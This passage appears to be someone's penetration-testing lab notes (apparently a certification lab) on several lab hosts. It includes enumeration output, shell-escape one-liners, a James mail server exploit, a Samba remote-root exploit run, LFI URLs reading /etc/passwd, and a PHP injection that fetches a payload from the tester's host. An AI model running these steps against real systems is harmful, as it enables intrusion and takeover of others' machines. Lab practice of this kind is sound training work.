root 1197 13:34 0:00 /usr/sbin/sshd
root 1200 13:34 0:03 /usr/sbin/httpd
mysql 1275 13:34 0:00 /bin/sh
root 1348 13:34 0:00 nginx:
nginx 1352 13:34 1:34 nginx:
mysql 1747 13:34 0:42 /usr/libexec/mysqld
root 1748 13:34 0:00 /usr/libexec/postfix/master
postfix 1768 13:34 0:00 qmgr
root 2592 13:34 0:00 /usr/sbin/CROND
otrs 2594 13:34 0:00 [sh]
otrs 2600 13:34 0:27 /usr/bin/perl
root 3013 14:20 0:00 [kworker/0:2H]
apache 3432 14:30 0:16 /usr/sbin/httpd
apache 3443 14:30 0:11 /usr/sbin/httpd
apache 3454 14:30 0:04 /usr/sbin/httpd
apache 3469 14:30 0:04 /usr/sbin/httpd
apache 3470 14:30 0:14 /opt/otrs/bin/c
apache 3503 14:30 0:19 /usr/sbin/httpd
apache 3545 14:42 0:04 /opt/otrs/bin/c
apache 3546 14:42 0:14 /usr/sbin/httpd
apache 3547 14:42 0:20 /usr/sbin/httpd
apache 3573 14:42 0:11 /usr/sbin/httpd
apache 3632 14:50 0:00 sh
apache 3633 14:50 0:00 /usr/bin/python
apache 3634 14:50 0:00 /bin/sh
root 3654 14:58 0:00 [kworker/0:0H]
root 3716 15:05 0:00 su
root 3717 15:05 0:00 bash
root 3727 15:08 0:00 python
root 3728 15:08 0:00 /bin/sh
root 3729 15:08 0:00 bash
root 3794 15:25 0:02 [kworker/u2:1]
root 4625 20:13 0:00 [kworker/u2:0]
apache 4672 20:27 0:00 sh
apache 4673 20:27 0:00 /usr/bin/python
apache 4674 20:27 0:00 /bin/sh
apache 4739 20:48 0:00 python
apache 4740 20:48 0:00 /bin/sh
apache 4741 20:49 0:00 /bin/bash

## Page 283

apache 4743 20:49 0:00 /bin/sh
  postfix 4980 21:47 0:00 pickup
  apache 5098 22:16 0:00 python
  apache 5099 22:16 0:00 /bin/bash
  apache 5103 22:17 0:00 /bin/sh
  root 5170 22:31 0:00 [kworker/0:2]
  otrs 5179 22:35 0:00 /usr/bin/perl
  otrs 5185 22:35 0:01 /usr/bin/perl
  otrs 5188 22:36 0:01 /usr/bin/perl
  otrs 5192 22:37 0:03 /usr/bin/perl
  apache 5202 22:39 0:00 python
  apache 5203 22:39 0:00 /bin/sh
  root 6674 23:06 0:00 [kworker/0:1]
  root 6692 23:11 0:00 [kworker/0:0]
  apache 6704 23:13 0:00 python
  apache 8036 23:13 0:00 /bin/sh
  apache 8037 23:13 0:00 ps
  apache 8038 23:13 0:00 awk

[+] Apache Version and Modules
  Server version: Apache/2.4.6 (CentOS)
  Server built: Nov 19 2015 21:43:13
  Compiled in modules:
  core.c
  mod_so.c
  http_core.c

[+] Apache Config File

[+] Sudo Version (Check out http://www.exploit-
db.com/search/?action=search&filter_page=1&filter_description=sudo)
  Sudo version 1.8.6p7
  Sudoers policy plugin version 1.8.6p7
  Sudoers file grammar version 42
  Sudoers I/O plugin version 1.8.6p7

[*] IDENTIFYING PROCESSES AND PACKAGES RUNNING AS ROOT OR OTHER SUPERUSER...

  root 284 13:34 0:00 [scsi_tmf_1]
  root 20 13:34 0:00 [kblockd]
  root 18 13:34 0:00 [kintegrityd]
  root 29 13:34 0:00 [khugepaged]
  root 2 13:34 0:00 [kthreadd]
  root 481 13:34 0:00 /usr/sbin/lvmetad
  root 551 13:34 0:00 [xfs-buf/sda1]
  root 6674 23:06 0:00 [kworker/0:1]
  root 260 13:34 0:00 [mpt_poll_0]
  root 94 13:34 0:00 [kauditd]
  root 264 13:34 0:00 [events_power_ef]
  root 389 13:34 0:00 [xfs-cil/dm-0]
  root 556 13:34 0:00 [xfs-cil/sda1]

## Page 284

root 11 13:34 0:06 [rcuos/0]
root 387 13:34 0:00 [xfs-data/dm-0]
root 263 13:34 0:00 [mpt/0]
root 388 13:34 0:00 [xfs-conv/dm-0]
root 7 13:34 0:00 [migration/0]
root 287 13:34 0:00 [scsi_tmf_2]
root 63 13:34 0:00 [deferwq]
root 3717 15:05 0:00 bash
  Possible Related Packages:
    bash-4.2.46-19.el7.x86_64
root 2592 13:34 0:00 /usr/sbin/CROND
root 27 13:34 0:17 [kswapd0]
root 5170 22:31 0:00 [kworker/0:2]
root 368 13:34 0:00 [kdmflush]
root 3728 15:08 0:00 /bin/sh
root 9 13:34 0:00 [rcuob/0]
root 485 13:34 0:00 /usr/lib/systemd/systemd-udevd
root 280 13:34 0:00 [scsi_tmf_0]
root 3 13:34 0:00 [ksoftirqd/0]
root 610 13:34 0:00 /usr/sbin/crond
root 3794 15:25 0:02 [kworker/u2:1]
root 42 13:34 0:00 [kpsmoused]
root 16 13:34 0:00 [perf]
root 1 13:34 0:03 /usr/lib/systemd/systemd
  Possible Related Packages:
    systemd-219-19.el7.x86_64
    systemd-libs-219-19.el7.x86_64
    systemd-sysv-219-19.el7.x86_64
root 385 13:34 0:00 [xfs_mru_cache]
root 3729 15:08 0:00 bash
  Possible Related Packages:
    bash-4.2.46-19.el7.x86_64
root 286 13:34 0:00 [scsi_eh_2]
root 681 13:34 0:00 /usr/sbin/NetworkManager
  Possible Related Packages:
    NetworkManager-1.0.6-27.el7.x86_64
    NetworkManager-libnm-1.0.6-27.el7.x86_64
    NetworkManager-tui-1.0.6-27.el7.x86_64
root 3654 14:58 0:00 [kworker/0:0H]
root 261 13:34 0:00 [ata_sff]
root 6692 23:11 0:00 [kworker/0:0]
root 281 13:34 0:00 [scsi_eh_1]
root 386 13:34 0:00 [xfs-buf/dm-0]
root 26 13:34 0:00 [khungtaskd]
root 41 13:34 0:00 [kmpath_rdacd]
root 358 13:34 0:00 [kdmflush]
root 558 13:34 0:00 [xfsaild/sda1]
root 31 13:34 0:00 [crypto]
root 1197 13:34 0:00 /usr/sbin/sshd
root 4625 20:13 0:00 [kworker/u2:0]
root 28 13:34 0:00 [ksmd]

## Page 285

root 552 13:34 0:00 [xfs-data/sda1]
root 13 13:34 0:00 [khelper]
root 39 13:34 0:00 [kthrotld]
root 19 13:34 0:00 [bioset]
root 595 13:34 0:00 /usr/bin/python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch
    python-setuptools-0.9.8-4.el7.noarch
    python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 279 13:34 0:00 [scsi_eh_0]
root 14 13:34 0:00 [kdevtmpfs]
root 3013 14:20 0:00 [kworker/0:2H]
root 384 13:34 0:00 [xfsalloc]
root 1195 13:34 0:04 /usr/bin/python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch

## Page 286

python-setuptools-0.9.8-4.el7.noarch
    python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 1748 13:34 0:00 /usr/libexec/postfix/master
root 570 13:34 0:00 /sbin/auditd
root 1348 13:34 0:00 nginx:
root 30 13:34 0:00 [fsnotify_mark]
root 594 13:34 0:00 /usr/lib/systemd/systemd-logind
root 554 13:34 0:00 [xfs-conv/sda1]
root 613 13:34 0:00 /sbin/agetty
root 8 13:34 0:00 [rcu_bh]
root 359 13:34 0:00 [bioset]
root 21 13:34 0:00 [md]
root 789 13:34 0:00 /usr/sbin/wpa_supplicant
  Possible Related Packages:
    wpa_supplicant-2.0-17.el7_1.x86_64
root 369 13:34 0:00 [bioset]
root 597 13:34 0:00 /usr/sbin/rsyslogd
root 44 13:34 0:00 [ipv6_addrconf]
root 607 13:34 0:26 /usr/bin/vmtoolsd
root 289 13:34 0:00 [ttm_swap]
root 390 13:34 0:15 [xfsaild/dm-0]
root 3727 15:08 0:00 python
  Possible Related Packages:
    audit-libs-python-2.4.1-5.el7.x86_64
    dbus-python-1.1.1-9.el7.x86_64
    libselinux-python-2.2.2-6.el7.x86_64
    libsemanage-python-2.1.10-18.el7.x86_64
    newt-python-0.52.15-4.el7.x86_64
    policycoreutils-python-2.2.5-20.el7.x86_64
    python-2.7.5-34.el7.x86_64
    python-IPy-0.75-6.el7.noarch
    python-backports-1.0-8.el7.x86_64
    python-backports-ssl_match_hostname-3.4.0.2-4.el7.noarch
    python-configobj-4.7.2-7.el7.noarch
    python-decorator-3.4.0-3.el7.noarch
    python-iniparse-0.4-9.el7.noarch
    python-libs-2.7.5-34.el7.x86_64
    python-perf-3.10.0-327.4.5.el7.x86_64
    python-pycurl-7.19.0-17.el7.x86_64
    python-pyudev-0.15-7.el7.noarch
    python-setuptools-0.9.8-4.el7.noarch
    python-slip-0.4.0-2.el7.noarch
    python-slip-dbus-0.4.0-2.el7.noarch
    python-urlgrabber-3.10-7.el7.noarch
    rpm-python-4.11.3-17.el7.x86_64
root 458 13:34 0:01 /usr/lib/systemd/systemd-journald
root 15 13:34 0:00 [netns]
root 3716 15:05 0:00 su

## Page 287

root 1200 13:34 0:03 /usr/sbin/httpd
    Possible Related Packages:
      httpd-2.4.6-40.el7.centos.x86_64
      httpd-tools-2.4.6-40.el7.centos.x86_64
  root 10 13:34 0:09 [rcu_sched]
  root 12 13:34 0:02 [watchdog/0]
  root 17 13:34 0:00 [writeback]

[*] ENUMERATING INSTALLED LANGUAGES/TOOLS FOR SPLOIT BUILDING...

[+] Installed Tools
  /usr/bin/awk
  /usr/bin/perl
  /usr/bin/python
  /usr/bin/vi
  /usr/bin/vim
  /usr/bin/find
  /usr/bin/wget

[+] Related Shell Escape Sequences...

  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  awk-->       awk 'BEGIN {system("/bin/bash")}'
  find-->      find / -exec /usr/bin/awk 'BEGIN {system("/bin/bash")}' \;
  perl-->      perl -e 'exec "/bin/bash";'

[*] FINDING RELEVENT PRIVILEGE ESCALATION EXPLOITS...

  Note: Exploits relying on a compile/scripting language not detected on this system are marked
with a '**' but should still be tested!

  The following exploits are ranked higher in probability of success because this script detected a
related running process, OS, or mounted file system
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**

  The following exploits are applicable to this kernel version and should be investigated as well
  - Kernel ia32syscall Emulation Privilege Escalation || http://www.exploit-db.com/exploits/15023
|| Language=c**
  - Sendpage Local Privilege Escalation || http://www.exploit-db.com/exploits/19933 ||
Language=ruby**
  - CAP_SYS_ADMIN to Root Exploit 2 (32 and 64-bit) || http://www.exploit-db.com/exploits/15944
|| Language=c**
  - CAP_SYS_ADMIN to root Exploit || http://www.exploit-db.com/exploits/15916 || Language=c**
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**
  - open-time Capability file_ns_capable() Privilege Escalation || http://www.exploit-
db.com/exploits/25450 || Language=c**

## Page 288

- open-time Capability file_ns_capable() - Privilege Escalation Vulnerability || http://www.exploit-
db.com/exploits/25307 || Language=c**




10.11.1.44
22 May 2018
17:07



https://10.11.1.44:8000/admin

https://www.youtube.com/watch?v=paCvmHgomP4




10.11.1.72- BETA
13 April 2018
00:14


HOST 10.11.0.72

ports discovered:

Discovered open port 25/tcp on 10.11.1.72
Discovered open port 80/tcp on 10.11.1.72
Discovered open port 22/tcp on 10.11.1.72

Discovered open port 110/tcp on 10.11.1.72

Discovered open port 111/tcp on 10.11.1.72
This is a rpcbind port = check nmap scripts for stuff.,

Discovered open port 2049/tcp on 10.11.1.72

what is that ?

Discovered open port 119/tcp on 10.11.1.72

what is that ?




2/tcp open ssh
25/tcp open smtp
80/tcp open http
110/tcp open pop3
111/tcp open rpcbind
119/tcp open nntp

## Page 289

2049/tcp open nfs



We will take every port and service and enumerate it slowly to find out what this has :)



22/tcp open ssh      syn-ack ttl 64 OpenSSH 5.8p1 Debian 7ubuntu1 (Ubuntu Linux; protocol 2.0)

Weak keys for SSH 5.8 ?




25/tcp open smtp syn-ack ttl 64 JAMES smtpd 2.3.2
|_smtp-commands: beta Hello nmap.scanme.org (10.11.0.72 [10.11.0.72]),

//nmap --script smtp-open-relay.nse -p 25 10.11.1.72
The server is a smtp over relay so it can send stuff...to others or get a shell ?? enumerate more

all of the SMTP NMAP WAS tested


64 Apache httpd 2.2.20

110/tcp open pop3 syn-ack ttl 64 JAMES pop3d 2.3.2

currently nothing on nmap


111/tcp open rpcbind syn-ack ttl 64 2-4 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2,3,4     111/tcp rpcbind
| 100000 2,3,4     111/udp rpcbind
| 100003 2,3,4    2049/tcp nfs
| 100003 2,3,4    2049/udp nfs
| 100005 1,2,3 39219/tcp mountd
| 100005 1,2,3 49858/udp mountd
| 100021 1,3,4 50989/udp nlockmgr
| 100021 1,3,4 54334/tcp nlockmgr
| 100024 1      34985/tcp status
| 100024 1      54861/udp status
| 100227 2,3     2049/tcp nfs_acl
|_ 100227 2,3     2049/udp nfs_acl


so its a way we can mount local files to the remote server RPC server .. we list the writeable shares
then mount a local one to it

## Page 290

119/tcp open nntp syn-ack ttl 64 JAMES nntpd (posting ok)

we can start to play with this service seems to be allowed

215 list of newsgroups follows
org.apache.avalon.dev 0 0 y
org.apache.avalon.user 0 0 y
org.apache.james.user 0 0 y
org.apache.james.dev 0 0 y
.


2049/tcp open nfs_acl syn-ack ttl 64 2-3 (RPC #100227)

NFS stands for Network File System and it is a service that can be found in Unix systems.
The purpose of NFS is to allow users to access shared directories in a network

There is no shares on the NFS to mount

root@kali:/usr/share/nmap/scripts# showmount -e 10.11.1.72
Export list for 10.11.1.72:
root@kali:/usr/share/nmap/scripts# exportfs -a
bash: exportfs: command not found
root@kali:/usr/share/nmap/scripts#
root@kali:/usr/share/nmap/scripts# showmount -e 10.11.1.72
Export list for 10.11.1.72:
root@kali:/usr/share/nmap/scripts# showmount -e 10.11.1.72^C
root@kali:/usr/share/nmap/scripts# mount -t nfs 10.11.1.72:/ /tmp
mount.nfs: access denied by server while mounting 10.11.1.72:/
root@kali:/usr/share/nmap/scripts#




root@kali:~/Desktop# python 35513.py 10.11.1.72
[+]Connecting to James Remote Administration Tool...
[+]Creating user...
[+]Connecting to James SMTP server...
[+]Sending payload...
[+]Done! Payload will be executed once somebody logs in.
root@kali:~/Desktop#


so the above exploit showed us that it can create a user on port 4555 ( which is a listening port for
james apache!!))
I NEED TO START ENUMERATING ALL PORTS!!

## Page 291

elp                     display this help
listusers                  display existing accounts
countusers                   display the number of existing accounts
adduser [username] [password]              add a new user
verify [username]                 verify if specified user exist
deluser [username]                 delete existing user
setpassword [username] [password]             sets a user's password
setalias [user] [alias]          locally forwards all email for 'user' to 'alias'
showalias [username]                 shows a user's current email alias
unsetalias [user]               unsets an alias for 'user'
setforwarding [username] [emailaddress] forwards a user's email to another email address
showforwarding [username]                shows a user's current email forwarding
unsetforwarding [username]               removes a forward
user [repositoryname]                change to another user repository
shutdown                      kills the current JVM (convenient when James is run as a daemon)
quit                     close connection



nmap -sSV -p- --defeat-rst-ratelimit


Password:


rcpt
<../../../../../../../../etc/bash_completion.d>


So there was a lot of ports open

I found 4555 logged in as root root on the JAMES remote administration tool 2,3,2
Then based on a exploit <>>

Listed the users and had /etc/bash_ from an exploit I ran however that did not do much for me,
So I reset the password of each one then logged on as the users on the pop3 account.
I had the ability to reset the passwords on the boxes.

## Page 292

Then I saw there is port 110 open so connected and login in as the users that displayed within the
Apache james control panel, all of the accounts had empty inboxes apart from "ryuu" which
contained an password from the I.T department

## Page 293

So quickly SSH on the machine but I had a limited shell which I managed to by pass by hitting "CTRL +
C" soon as I entered my password.. This escaped the script of .bashrc running :)
So then I had very limited shell still I done bunch of things that has been listed in the escape shell
section
ESCAPING SHELL

Currently trying to privilege escalation.
Enumeration begins



ryuu@beta:/$ uname -a
Linux beta 3.0.0-12-generic #20-Ubuntu SMP Fri Oct 7 14:50:42 UTC 2011 i686 i686 i386 GNU/Linux
ryuu@beta:/$ lsb_release -a
No LSB modules are available.
Distributor ID:     Ubuntu
Description:     Ubuntu 11.10
Release:      11.10
Codename:        oneiric
ryuu@beta:/$

After trying multiple exploits, the basic google of the kernal exploit and ubuntu 11.10 was done,

The exploit for linux kernel 2.6.39 < 3.2.2 Gentoo - therefor the exploit would be valid coz the
kernel is 3.0.0-12

## Page 294

# ls
proof.txt
# md5sum proof.txt
909075a51ebe341fd9a3e4119e483450 proof.txt
# cat proof.txt
7ccae11dc3ecb5f65e41b169b05f2c65




# whoami
root
# hostname
beta
#

## Page 295

Created an account called behnam with pass: king99



Path escpaing




Barry
18 April 2018
23:16


shopping list of exploits to check and also lets login to every single service and see what they provide
:)

80/tcp open http     Apache httpd 2.0.40 ((Red Hat Linux))
21/tcp open ftp     vsftpd 1.1.3 -    anonymous login but no exploit no permissions either
| ftp-anon: Anonymous FTP login allowed (FTP code 230)

22/tcp open ssh           OpenSSH 3.5p1 (protocol 1.99)

111/tcp open rpcbind         2 (RPC #100000) -- access the port by rpcinfo -p 10.11.1.115


 nmap 10.11.1.115 --script smb-os-discovery.nse -p445,139 -v

139/tcp open netbios-ssn Samba smbd (workgroup: MYGROUP) -- smb is open on it

enum4linux can back with TOPHAT\root and other users


smbclient -L //10.11.1.115 :
nonymous login successful

       Sharename      Type Comment
       --------- ---- -------
       IPC$       IPC    IPC Service (Samba Server)
       ADMIN$        IPC    IPC Service (Samba Server)
Server does not support EXTENDED_SECURITY but 'client use spnego = yes' and 'client ntlmv2 auth =
yes' is set
Anonymous login successful

      Server          Comment
      ---------     -------

      Workgroup       Master
      --------- -------
      MYGROUP          BARRY

      logged into /IPC$

## Page 296

smbclient //10.11.1.115/IPC$ -N

      \\logged in as well :
      rpcclient -u "" 10.11.1.115

       netname: IPC$
       remark:    IPC Service (Samba Server)
       path:   C:\tmp
       password:
netname: ADMIN$
       remark:    IPC Service (Samba Server)
       path:   C:\tmp
       password:
rpcclient $>




143/tcp open imap        UW imapd 2001.315rh - nothing
199/tcp open smux        Linux SNMP multiplexer - need to check later on

443/tcp open ssl/http Apache httpd 2.0.40 ((Red Hat Linux)) -correct

3306/tcp open mysql       MySQL (unauthorized)
32768/tcp open status     1 (RPC #100024)

it is runnning top hat .. look for exploits on that
webazlier version 2.01 ? exploit ?
webmail uses squrrelmail version 1.2.10 exploit ? started with this .



Host script results:
|_clock-skew: mean: -6s, deviation: 0s, median: -6s
| nbstat: NetBIOS name: TOPHAT, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:
| TOPHAT<00>         Flags: <unique><active>
| TOPHAT<03>         Flags: <unique><active>
| TOPHAT<20>         Flags: <unique><active>
| MYGROUP<00>          Flags: <group><active>
|_ MYGROUP<1e>          Flags: <group><active>

## Page 297

shown: 989 closed ports
PORT STATE SERVICE VERSION
21/tcp open ftp          vsftpd 1.1.3
| ftp-anon: Anonymous FTP login allowed (FTP code 230)
|_drwxr-xr-x 2 0         0       4096 Feb 28 2003 pub
22/tcp open ssh           OpenSSH 3.5p1 (protocol 1.99)
| ssh-hostkey:
| 1024 36:70:a4:9f:32:47:ac:57:3f:ef:a1:ec:0b:ba:44:1b (RSA1)
| 1024 64:79:7d:c6:a2:63:32:54:f0:d9:2b:f3:5d:c7:d2:69 (DSA)
|_ 1024 48:fb:39:3d:30:82:50:de:66:69:c5:ca:45:62:c0:dc (RSA)
|_sshv1: Server supports SSHv1
25/tcp open smtp?
|_smtp-commands: Couldn't establish connection on port 25
80/tcp open http           Apache httpd 2.0.40 ((Red Hat Linux))
| http-methods:
| Supported Methods: GET HEAD POST OPTIONS TRACE
|_ Potentially risky methods: TRACE
|_http-server-header: Apache/2.0.40 (Red Hat Linux)
|_http-title: Test Page for the Apache Web Server on Red Hat Linux
111/tcp open rpcbind 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2            111/tcp rpcbind
| 100000 2            111/udp rpcbind
| 100024 1           32768/tcp status
| 100024 1           32768/udp status
|_ 391002 2           32769/tcp sgi_fam
139/tcp open netbios-ssn Samba smbd (workgroup: MYGROUP)
143/tcp open imap           UW imapd 2001.315rh
|_imap-capabilities: MULTIAPPEND completed CAPABILITY IMAP4REV1 OK SCAN STARTTLS
MAILBOX-REFERRALS THREAD=REFERENCES THREAD=ORDEREDSUBJECT SORT LOGIN-REFERRALS
AUTH=LOGINA0001 NAMESPACE IDLE
| ssl-cert: Subject:
commonName=localhost.localdomain/organizationName=SomeOrganization/stateOrProvinceName
=SomeState/countryName=--
| Issuer:
commonName=localhost.localdomain/organizationName=SomeOrganization/stateOrProvinceName
=SomeState/countryName=--
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: md5WithRSAEncryption
| Not valid before: 2007-01-16T06:07:45
| Not valid after: 2008-01-16T06:07:45
| MD5: 1be1 70c2 4561 74a1 f44e e3bf f085 614d
|_SHA-1: 720d 54ef be48 1888 7d60 2aef f869 6756 fc10 ee89
|_ssl-date: 2018-04-18T19:11:18+00:00; -6s from scanner time.
199/tcp open smux           Linux SNMP multiplexer
443/tcp open ssl/http Apache httpd 2.0.40 ((Red Hat Linux))
| http-methods:
| Supported Methods: GET HEAD POST OPTIONS TRACE

## Page 298

|_ Potentially risky methods: TRACE
|_http-server-header: Apache/2.0.40 (Red Hat Linux)
|_http-title: Test Page for the Apache Web Server on Red Hat Linux
| ssl-cert: Subject: commonName=redhat/organizationName=ACME LOCAL
LTD/stateOrProvinceName=Berkshire/countryName=GB
| Issuer: commonName=redhat/organizationName=ACME LOCAL
LTD/stateOrProvinceName=Berkshire/countryName=GB
| Public Key type: rsa
| Public Key bits: 1024
| Signature Algorithm: md5WithRSAEncryption
| Not valid before: 2007-01-16T14:54:43
| Not valid after: 2008-01-16T14:54:43
| MD5: e900 ada0 dfea 0408 06cd ddee 15fd 7d8b
|_SHA-1: 3b9a 70e7 870e 11b8 a221 5af7 bae9 dd03 ce90 3cbc
|_ssl-date: 2018-04-18T19:11:16+00:00; -6s from scanner time.
| sslv2:
| SSLv2 supported
| ciphers:
| SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
| SSL2_RC4_64_WITH_MD5
| SSL2_RC2_128_CBC_WITH_MD5
| SSL2_DES_192_EDE3_CBC_WITH_MD5
| SSL2_RC4_128_WITH_MD5
| SSL2_RC4_128_EXPORT40_WITH_MD5
|_ SSL2_DES_64_CBC_WITH_MD5
3306/tcp open mysql         MySQL (unauthorized)
32768/tcp open status 1 (RPC #100024)
MAC Address: 00:50:56:89:3C:EC (VMware)
Device type: WAP|remote management|specialized|print server|switch|media device|general
purpose|broadband router
Running (JUST GUESSING): AVM embedded (94%), Dell embedded (94%), Google embedded (94%),
HP embedded (94%), Philips embedded (94%), Linux 2.4.X|2.6.X (94%)
OS CPE: cpe:/h:avm:fritz%21box_fon_wlan_7170 cpe:/h:dell:remote_access_card:5
cpe:/o:linux:linux_kernel:2.4.21 cpe:/o:linux:linux_kernel:2.6 cpe:/o:linux:linux_kernel:2.4.20
cpe:/o:linux:linux_kernel:2.6.18
Aggressive OS guesses: AVM FRITZ!Box FON WLAN 7170 WAP (94%), Dell Remote Access Controller
5/I (DRAC 5/I) (94%), Google Mini search appliance (94%), HP 4200 PSA (Print Server Appliance)
model J4117A (94%), HP Brocade 4Gb SAN switch or (94%), Linux 2.4.21 (embedded) (94%), Linux
2.6.15 - 2.6.26 (likely embedded) (94%), Linux 2.6.29 (Gentoo) (94%), Linux 2.4.20 (94%), Motorola
SURFboard SB6120 or SB6141 cable modem (Linux 2.6.18) (94%)
No exact OS matches for host (test conditions non-ideal).
Uptime guess: 0.970 days (since Tue Apr 17 15:55:32 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=195 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: Host: tophat.acme.local; OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: -6s, deviation: 0s, median: -6s
| nbstat: NetBIOS name: TOPHAT, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
| Names:

## Page 299

| TOPHAT<00>                 Flags: <unique><active>
| TOPHAT<03>                 Flags: <unique><active>
| TOPHAT<20>                 Flags: <unique><active>
| MYGROUP<00>                  Flags: <group><active>
|_ MYGROUP<1e>                  Flags: <group><active>

TRACEROUTE
HOP RTT   ADDRESS
1 160.44 ms 10.11.1.115

NSE: Script Post-scanning.
Initiating NSE at 15:11
Completed NSE at 15:11, 0.00s elapsed
Initiating NSE at 15:11
Completed NSE at 15:11, 0.00s elapsed
Read data files from: /usr/bin/../share/nmap
OS and Service detection performed. Please report any incorrect results at
https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 204.37 seconds
       Raw packets sent: 1240 (59.936KB) | Rcvd: 1351 (106.915KB)
root@kali:~/Desktop/webserver#




oot@kali:/usr/share/nmap/scripts# nbtscan 10.11.1.115
Doing NBT name scan for addresses from 10.11.1.115

IP address         NetBIOS Name Server User                          MAC address
------------------------------------------------------------------------------
10.11.1.115 TOPHAT                     <server> TOPHAT                 00:00:00:00:00:00
root@kali:/usr/share/nmap/scripts#

Follow Alpha enum


So it worked!

https://www.exploit-db.com/exploits/10/

oot@kali:~/Downloads# ./sambal -b 0 -v 10.11.1.115
samba-2.2.8 < remote root exploit by eSDee (www.netric.org|be)
--------------------------------------------------------------
+ Verbose mode.
+ Bruteforce mode. (Linux)
+ Host is running samba.
+ Using ret: [0xbffffed4]
+ Using ret: [0xbffffda8]

## Page 300

+ Using ret: [0xbffffc7c]
+ Using ret: [0xbffffb50]
+ Using ret: [0xbffffa24]
+ Using ret: [0xbffff8f8]
+ Using ret: [0xbffff7cc]
+ Using ret: [0xbffff6a0]
+ Using ret: [0xbffff574]
+ Using ret: [0xbffff448]
+ Using ret: [0xbffff31c]
+ Worked!
--------------------------------------------------------------
*** JE MOET JE MUIL HOUWE
Linux tophat.acme.com 2.4.20-8 #1 Thu Mar 13 17:54:28 EST 2003 i686 i686 i386 GNU/Linux
uid=0(root) gid=0(root) groups=99(nobody)


cd /root
cat proof.txt
377bbe9add593ba528fd9bd3104d2f25




116 – good php
19 April 2018
23:39

## Page 301

Try to foollow the above with the table and row :)

116

/usr/local/www/apache24/data // location of the apache

OS: cpe:/o:freebsd:freebsd:9.0
OS details: FreeBSD 9.0-RELEASe

is vulner :

https://www.exploit-db.com/exploits/28718/
https://www.exploit-db.com/exploits/26368/
https://packetstormsecurity.com/files/122135/FreeBSD-9.0-Privilege-Escalation.html
https://www.exploit-db.com/exploits/26368/
https://github.com/Kabot/Unix-Privilege-Escalation-Exploits-Pack/tree/master/BSD/2012/CVE-2012-
0217%20(FreeBSD%208.3%20-%209.0%20amd64%20privesc%20)

## Page 302

http://10.11.1.116/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../etc/pass
wd

http://10.11.1.116/administrator/alerts/alertConfigField.php?urlConfig=http://10.11.0.72:8000/ftp.t
xt

http://10.11.1.116/db/

index.php?way=http://cirt.net/rfiinc.txt???????????????


<?php system("fetch http://10.11.0.72:80/php.txt -O usr/local/databases/php.php");?>

it works we need to make it run :

http://10.11.1.116/administrator/alerts/alertConfigField.php?urlConfig=../../../../../../../../../usr/loca
l/databases/shell.php

We basically need to call the table we create then it will run the funcation then call php.php

Demo : https://v3ded.github.io/ctf/zico2.html

# $FreeBSD: release/9.0.0/etc/master.passwd 218047 2011-01-28 22:29:38Z pjd $
#
root:*:0:0:Charlie &:/root:/bin/csh
toor:*:0:0:Bourne-again Superuser:/root:
daemon:*:1:1:Owner of many system processes:/root:/usr/sbin/nologin
operator:*:2:5:System &:/:/usr/sbin/nologin
bin:*:3:7:Binaries Commands and Source:/:/usr/sbin/nologin
tty:*:4:65533:Tty Sandbox:/:/usr/sbin/nologin
kmem:*:5:65533:KMem Sandbox:/:/usr/sbin/nologin
games:*:7:13:Games pseudo-user:/usr/games:/usr/sbin/nologin
news:*:8:8:News Subsystem:/:/usr/sbin/nologin
man:*:9:9:Mister Man Pages:/usr/share/man:/usr/sbin/nologin
sshd:*:22:22:Secure Shell Daemon:/var/empty:/usr/sbin/nologin
smmsp:*:25:25:Sendmail Submission User:/var/spool/clientmqueue:/usr/sbin/nologin
